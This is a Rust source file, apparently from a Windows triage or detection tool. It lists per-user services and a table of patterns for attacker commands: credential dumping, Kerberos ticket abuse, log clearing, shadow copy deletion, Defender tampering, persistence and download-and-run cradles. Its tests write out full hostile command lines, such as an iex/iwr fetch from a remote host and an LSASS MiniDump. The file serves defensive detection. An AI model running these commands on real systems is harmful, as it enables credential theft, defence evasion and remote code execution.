//! What the page knows by name: the services that Windows installs for each
//! user, and commands with a meaning that is well known. All of it decides what
//! comes first, and none of it is a verdict: anything can have any name.

use super::windows::normal;
use crate::action::text::{arguments, file_name};

/// The services that Windows installs for each user who logs on, without the
/// `_1a2b3` that follows, with what each has after `svchost.exe`, "" for the one
/// that has a program of its own. By the records of Windows 11 and Server 2022,
/// and "Per-user services in Windows" (Microsoft Learn).
const OF_USERS: [(&str, &str); 24] = [
    ("aarsvc", "-k aarsvcgroup -p"),
    ("bcastdvruserservice", "-k bcastdvruserservice"),
    ("bluetoothuserservice", "-k bthappgroup -p"),
    ("captureservice", "-k localservice -p"),
    ("cbdhsvc", "-k clipboardsvcgroup -p"),
    ("cdpusersvc", "-k unistacksvcgroup"),
    ("cloudbackuprestoresvc", "-k unistacksvcgroup"),
    ("consentuxusersvc", "-k devicesflow"),
    ("credentialenrollmentmanagerusersvc", ""),
    ("deviceassociationbrokersvc", "-k devicesflow -p"),
    ("devicepickerusersvc", "-k devicesflow"),
    ("devicesflowusersvc", "-k devicesflow"),
    ("messagingservice", "-k unistacksvcgroup"),
    ("npsmsvc", "-k localservice -p"),
    ("onesyncsvc", "-k unistacksvcgroup"),
    ("p9rdrservice", "-k p9rdrservice -p"),
    ("penservice", "-k penservice"),
    ("pimindexmaintenancesvc", "-k unistacksvcgroup"),
    ("printworkflowusersvc", "-k printworkflow"),
    ("udkusersvc", "-k udksvcgroup"),
    ("unistoresvc", "-k unistacksvcgroup"),
    ("userdatasvc", "-k unistacksvcgroup"),
    ("webthreatdefusersvc", "-k localsystemnetworkrestricted -p"),
    ("wpnuserservice", "-k unistacksvcgroup"),
];

/// Whether a service is one of those that Windows installs for each user: by
/// its name, and by its program, which is one of two.
pub(super) fn is_of_a_user(name: &str, program: &str) -> bool {
    let programs = [SVCHOST, ENROLLMENT];
    service_of_a_user(name).is_some() && programs.contains(&&*normal(program).1)
}

const SVCHOST: &str = r"%windir%\system32\svchost.exe";
const ENROLLMENT: &str = r"%windir%\system32\credentialenrollmentmanager.exe";

/// Which of [`OF_USERS`] a service is by its name, and what follows that name.
fn service_of_a_user(name: &str) -> Option<(usize, String)> {
    let name = name.to_lowercase();
    let (service, suffix) = name.rsplit_once('_')?;
    let is_hex = suffix.len() >= 4 && suffix.chars().all(|c| c.is_ascii_hexdigit());
    let at = OF_USERS.iter().position(|(known, _)| *known == service);
    at.filter(|_| is_hex).map(|at| (at, suffix.to_owned()))
}

/// The same of a service that has the very command that Windows gives it, too.
pub(super) fn whole_service_of_a_user(
    name: &str,
    program: &str,
    line: &str,
) -> Option<(usize, String)> {
    let (at, suffix) = service_of_a_user(name)?;
    let given = arguments(line, program)?;
    let given: Vec<String> = given.split_whitespace().map(str::to_lowercase).collect();
    let (_, own) = OF_USERS[at];
    let host = if own.is_empty() { ENROLLMENT } else { SVCHOST };
    (normal(program).1 == host && given.join(" ") == own).then_some((at, suffix))
}

/// A command that is worth reading: what it does, the program that its line
/// has to name, "" for any, and what else has to be in it.
type Pattern = (Purpose, &'static str, &'static [&'static str]);

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub(super) enum Purpose {
    /// Reading the memory of LSASS, or the registry hives and the database
    /// that hold passwords.
    Credentials,
    /// Replication from a domain controller, and making or using tickets.
    Tickets,
    Encoded,
    ClearingLogs,
    ShadowCopies,
    /// Creating users, or adding to groups.
    Accounts,
    /// Clients that run commands on other computers.
    Remote,
    /// Turning off protection.
    Protection,
    /// What starts again by itself: keys of the registry that name programs.
    Persistence,
    /// Programs of Windows that fetch and run what others wrote.
    Downloads,
}

use Purpose::*;

/// In the order in which those of one purpose are chosen. Blanks are one, and
/// quotes and `^` are left out, before a command is compared.
const PATTERNS: [Pattern; 113] = [
    (Credentials, "", &["comsvcs", "minidump"]),
    (Credentials, "", &["comsvcs", "#24"]),
    (Credentials, "", &["lsass", ".dmp"]),
    (Credentials, "", &["procdump", "lsass"]),
    (Credentials, "reg", &[" save ", r"hklm\sam"]),
    (Credentials, "reg", &[" save ", r"hklm\security"]),
    (Credentials, "reg", &[" save ", r"hklm\system"]),
    (Credentials, "reg", &[" save ", r"hkey_local_machine\s"]),
    (Credentials, "ntdsutil", &["ifm"]),
    (Credentials, "", &["ntds.dit"]),
    (Credentials, "", &["lsadump::sam"]),
    (Credentials, "", &["lsadump::secrets"]),
    (Credentials, "", &["lsadump::cache"]),
    (Credentials, "", &["lsadump::lsa"]),
    (Tickets, "", &["sekurlsa::pth"]),
    (Credentials, "", &["sekurlsa::"]),
    (Credentials, "", &["nanodump"]),
    (Tickets, "", &["dcsync"]),
    (Tickets, "", &["kerberos::golden"]),
    (Tickets, "", &["rubeus"]),
    (Tickets, "", &["dcshadow"]),
    (Tickets, "", &["kerberos::ptt"]),
    (Tickets, "", &["kerberos::"]),
    (Tickets, "", &["kerberoast"]),
    (Tickets, "", &["asreproast"]),
    (Tickets, "", &["asktgt"]),
    (Encoded, "", &[]),
    (ClearingLogs, "wevtutil", &[" cl "]),
    (ClearingLogs, "wevtutil", &["clear-log"]),
    (ClearingLogs, "", &["clear-eventlog"]),
    (ClearingLogs, "", &["remove-eventlog"]),
    (ClearingLogs, "", &["event::clear"]),
    (ClearingLogs, "", &["event::drop"]),
    (ClearingLogs, "fsutil", &["deletejournal"]),
    (ShadowCopies, "vssadmin", &["delete"]),
    (ShadowCopies, "vssadmin", &["create"]),
    (ShadowCopies, "vssadmin", &["resize"]),
    (ShadowCopies, "wmic", &["shadowcopy"]),
    (ShadowCopies, "", &["win32_shadowcopy"]),
    (ShadowCopies, "", &["harddiskvolumeshadowcopy"]),
    (ShadowCopies, "diskshadow", &[]),
    (ShadowCopies, "wbadmin", &["delete"]),
    (ShadowCopies, "bcdedit", &["recoveryenabled"]),
    (Accounts, "net", &[" user ", "/add"]),
    (Accounts, "net", &[" localgroup ", "/add"]),
    (Accounts, "net", &[" group ", "/add"]),
    (Accounts, "net1", &[" user ", "/add"]),
    (Accounts, "net1", &[" localgroup ", "/add"]),
    (Accounts, "net1", &[" group ", "/add"]),
    (Accounts, "", &["new-localuser"]),
    (Accounts, "", &["add-localgroupmember"]),
    (Accounts, "", &["new-aduser"]),
    (Accounts, "", &["add-adgroupmember"]),
    (Remote, "psexec", &[]),
    (Remote, "psexec64", &[]),
    (Remote, "paexec", &[]),
    (Remote, "wmic", &["/node:"]),
    (Remote, "winrs", &[]),
    (Remote, "", &["invoke-command", "-computername"]),
    (Remote, "", &["enter-pssession"]),
    (Remote, "", &["new-pssession"]),
    (Remote, "", &["invoke-wmimethod", "-computername"]),
    (Remote, "sc", &[r" \\"]),
    (Remote, "schtasks", &[" /s "]),
    (Remote, "at", &[r" \\"]),
    // Where the clients of Impacket have the output written.
    (Remote, "", &[">", r"\\127.0.0.1\"]),
    (Remote, "", &[">", r"\\localhost\"]),
    (Remote, "", &[">", r"\\%computername%\"]),
    (Protection, "", &["set-mppreference", "-disable"]),
    (Protection, "", &["mppreference", "-exclusion"]),
    (Protection, "", &["disableantispyware"]),
    (Protection, "", &["disablerealtimemonitoring"]),
    (Protection, "netsh", &["firewall", " off"]),
    (Protection, "sc", &[" stop ", " windefend"]),
    (Protection, "sc", &[" config ", " windefend"]),
    (Protection, "sc", &[" delete ", " windefend"]),
    (Protection, "sc", &[" failure ", " windefend"]),
    (Protection, "mpcmdrun", &["-removedefinitions"]),
    (Protection, "", &["uselogoncredential"]),
    (Protection, "", &["runasppl"]),
    (Protection, "", &["misc::skeleton"]),
    (Persistence, "reg", &[" add ", r"\currentversion\run"]),
    (Persistence, "reg", &[" add ", r"\winlogon"]),
    (
        Persistence,
        "reg",
        &[" add ", "image file execution options"],
    ),
    (Persistence, "reg", &[" add ", r"\services\"]),
    // Its keys are in the file.
    (Persistence, "reg", &[" import "]),
    (Persistence, "", &["itemproperty", r"\currentversion\run"]),
    (Persistence, "", &["itemproperty", r"\winlogon"]),
    (
        Persistence,
        "",
        &["itemproperty", "image file execution options"],
    ),
    (Downloads, "", &["downloadstring"]),
    (Downloads, "", &["downloadfile"]),
    (Downloads, "", &["downloaddata"]),
    (Downloads, "iex", &["iwr"]),
    (Downloads, "iex", &["irm"]),
    (Downloads, "iex", &["invoke-webrequest"]),
    (Downloads, "iex", &["invoke-restmethod"]),
    (Downloads, "iex", &["webclient"]),
    (Downloads, "", &["invoke-expression", "iwr"]),
    (Downloads, "", &["invoke-expression", "irm"]),
    (Downloads, "", &["invoke-expression", "invoke-webrequest"]),
    (Downloads, "", &["invoke-expression", "invoke-restmethod"]),
    (Downloads, "", &["invoke-expression", "webclient"]),
    (Downloads, "certutil", &["urlcache"]),
    (Downloads, "certutil", &[" -decode"]),
    (Downloads, "certutil", &[" /decode"]),
    (Downloads, "bitsadmin", &["/transfer"]),
    (Downloads, "mshta", &["http"]),
    (Downloads, "mshta", &["script:"]),
    (Downloads, "regsvr32", &["http"]),
    (Downloads, "rundll32", &["http"]),
    (Downloads, "rundll32", &["script:"]),
    (Downloads, "regsvr32", &["script:"]),
    // Whatever else it was told to do.
    (Credentials, "", &["mimikatz"]),
];

/// The first pattern that a command matches, by its place in the list.
pub(super) fn pattern(image: &str, line: &str) -> Option<usize> {
    let mut text = String::with_capacity(line.len() + 2);
    text.push(' ');
    // A command can leave out its program, or name another one.
    let is_named = crate::action::text::arguments(line, image).is_some();
    let image = if is_named { "" } else { file_name(image) };
    for c in image.chars().chain([' ']).chain(line.chars()).chain([' ']) {
        match c {
            '"' | '\'' | '^' | '`' => {}
            _ if c.is_whitespace() => {
                if !text.ends_with(' ') {
                    text.push(' ');
                }
            }
            _ => text.extend(c.to_lowercase()),
        }
    }
    PATTERNS.iter().position(|(purpose, program, parts)| {
        (program.is_empty() || names(&text, program))
            && parts.iter().all(|part| text.contains(part))
            && (*purpose != Encoded || is_encoded(&text))
    })
}

pub(super) fn purpose(pattern: usize) -> Option<Purpose> {
    PATTERNS.get(pattern).map(|(purpose, ..)| *purpose)
}

/// What to look for to find the commands of a pattern: `"reg" + "save"`.
pub(super) fn words(pattern: usize) -> String {
    let Some((purpose, program, parts)) = PATTERNS.get(pattern) else {
        return String::new();
    };
    if *purpose == Encoded {
        return r#""powershell" + "-e""#.to_owned();
    }
    let program = Some(program).filter(|program| !program.is_empty());
    let words = program.into_iter().chain(parts.iter());
    let words: Vec<String> = words.map(|word| format!("\"{}\"", word.trim())).collect();
    words.join(" + ")
}

/// Whether a command names a program, with or without its folder or `.exe`.
fn names(text: &str, program: &str) -> bool {
    text.match_indices(program).any(|(at, _)| {
        let after = &text[at + program.len()..];
        let after = after.strip_prefix(".exe").unwrap_or(after);
        let is_start = |c: char| matches!(c, ' ' | '\\' | '/' | '(' | '{' | '&' | '|' | ';');
        text[..at].ends_with(is_start) && after.starts_with([' ', '(', ')', '}', '&', '|', ';'])
    })
}

/// Whether PowerShell is given its commands in Base64: any start of
/// `-EncodedCommand`, or `-ec`, and then text that can be that.
fn is_encoded(text: &str) -> bool {
    if !["powershell", "pwsh"]
        .iter()
        .any(|shell| names(text, shell))
    {
        return false;
    }
    let mut words = text.split(' ').peekable();
    while let Some(word) = words.next() {
        let flag = word.strip_prefix(['-', '/']).unwrap_or("");
        let is_flag = !flag.is_empty() && ("encodedcommand".starts_with(flag) || flag == "ec");
        let is_base64 = |text: &&str| {
            let is_of = |c: char| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=');
            text.len() >= 16 && text.chars().all(is_of)
        };
        if is_flag && words.peek().is_some_and(is_base64) {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_command_is_known_in_any_way_it_is_written() {
        let of = |line| pattern("x.exe", line).and_then(purpose);
        for (line, purpose) in [
            (
                r#"C:\Windows\System32\RUNDLL32.exe "C:\w\ComSvcs.dll",  MiniDump 7 x full"#,
                Credentials,
            ),
            (r"reg.exe  save HKLM\SAM x", Credentials),
            (r#"cmd /c "r^eg save hklm\sam x""#, Credentials),
            ("Invoke-Mimikatz", Credentials),
            ("m.exe lsadump::dcsync /user:x", Tickets),
            ("PowerShell -e SQBFAFgAIAAoAE4AZQB3", Encoded),
            ("pwsh.exe /EncodedC SQBFAFgAIAAoAE4AZQB3", Encoded),
            ("wevtutil cl Security", ClearingLogs),
            ("vssadmin.exe Delete Shadows", ShadowCopies),
            ("net  localgroup administrators x /add", Accounts),
            (r"sc \\FS02 create x", Remote),
            ("netsh advfirewall set allprofiles state off", Protection),
            ("sc stop WinDefend", Protection),
            ("sc.exe config windefend start= disabled", Protection),
            ("sc delete windefend", Protection),
            ("sc failure windefend reset= 0", Protection),
            (
                r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d y",
                Persistence,
            ),
            (
                r"REG.EXE ADD HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce /v x",
                Persistence,
            ),
            (
                r#"reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell"#,
                Persistence,
            ),
            (
                r#"reg add "HKLM\x\Image File Execution Options\sethc.exe" /v Debugger"#,
                Persistence,
            ),
            (
                r"reg add HKLM\SYSTEM\CurrentControlSet\Services\x /v ImagePath",
                Persistence,
            ),
            (r"reg import C:\x.reg", Persistence),
            (
                r"powershell Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run x y",
                Persistence,
            ),
            ("powershell -c iex(iwr http://10.0.0.7/x)", Downloads),
            (
                "powershell IEX (New-Object Net.WebClient).DownloadString('http://x')",
                Downloads,
            ),
            ("powershell iwr http://x | iex", Downloads),
            (
                "powershell Invoke-Expression $(Invoke-WebRequest x)",
                Downloads,
            ),
            (
                "powershell $c=New-Object System.Net.WebClient;iex $c.x",
                Downloads,
            ),
            ("certutil.exe -urlcache -split -f http://x y", Downloads),
            ("certutil /decode a b", Downloads),
            ("bitsadmin /transfer x http://x y", Downloads),
            ("mshta http://x/y.hta", Downloads),
            ("mshta.exe javascript:x", Downloads),
            ("regsvr32 /s /n /u /i:https://x/y.sct scrobj.dll", Downloads),
            (
                r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ""#,
                Downloads,
            ),
            (
                r"cmd.exe /Q /c dir 1> \\127.0.0.1\ADMIN$\__1.2 2>&1",
                Remote,
            ),
            (r"cmd /c x ^> \\localhost\C$\o", Remote),
            ("m.exe sekurlsa::pth /user:x", Tickets),
            ("m.exe kerberos::ptt x.kirbi", Tickets),
        ] {
            assert_eq!(of(line), Some(purpose), "{line}");
        }
        for other in [
            "",
            "internet user x /add",
            "powershell -ExecutionPolicy Bypass -File SQBFAFgAIAAoAE4AZQB3.ps1",
            "powershell -e",
            "net user",
            "reg query hklm\\sam",
            "sc query",
            "sc query windefend",
            "sc.exe qc WinDefend",
            "sc.exe query type= service state= all",
            r"reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
            r"reg add HKCU\Software\x /v y",
            "certutil -hashfile x",
            "certutil -dump x",
            "bitsadmin /list",
            "rundll32.exe shell32.dll,Control_RunDLL",
            "regsvr32 /s x.dll",
            "netsh interface show interface",
            "klist",
            "icacls x",
            r"C:\x\iexplore.exe http://x/iwr",
            r"dir \\127.0.0.1\ADMIN$",
        ] {
            assert_eq!(of(other), None, "{other}");
        }
        assert_eq!(pattern("Rubeus.exe", "").and_then(purpose), Some(Tickets));
        assert_eq!(
            pattern(r"C:\x\PsExec64.exe", "").and_then(purpose),
            Some(Remote)
        );
    }
}
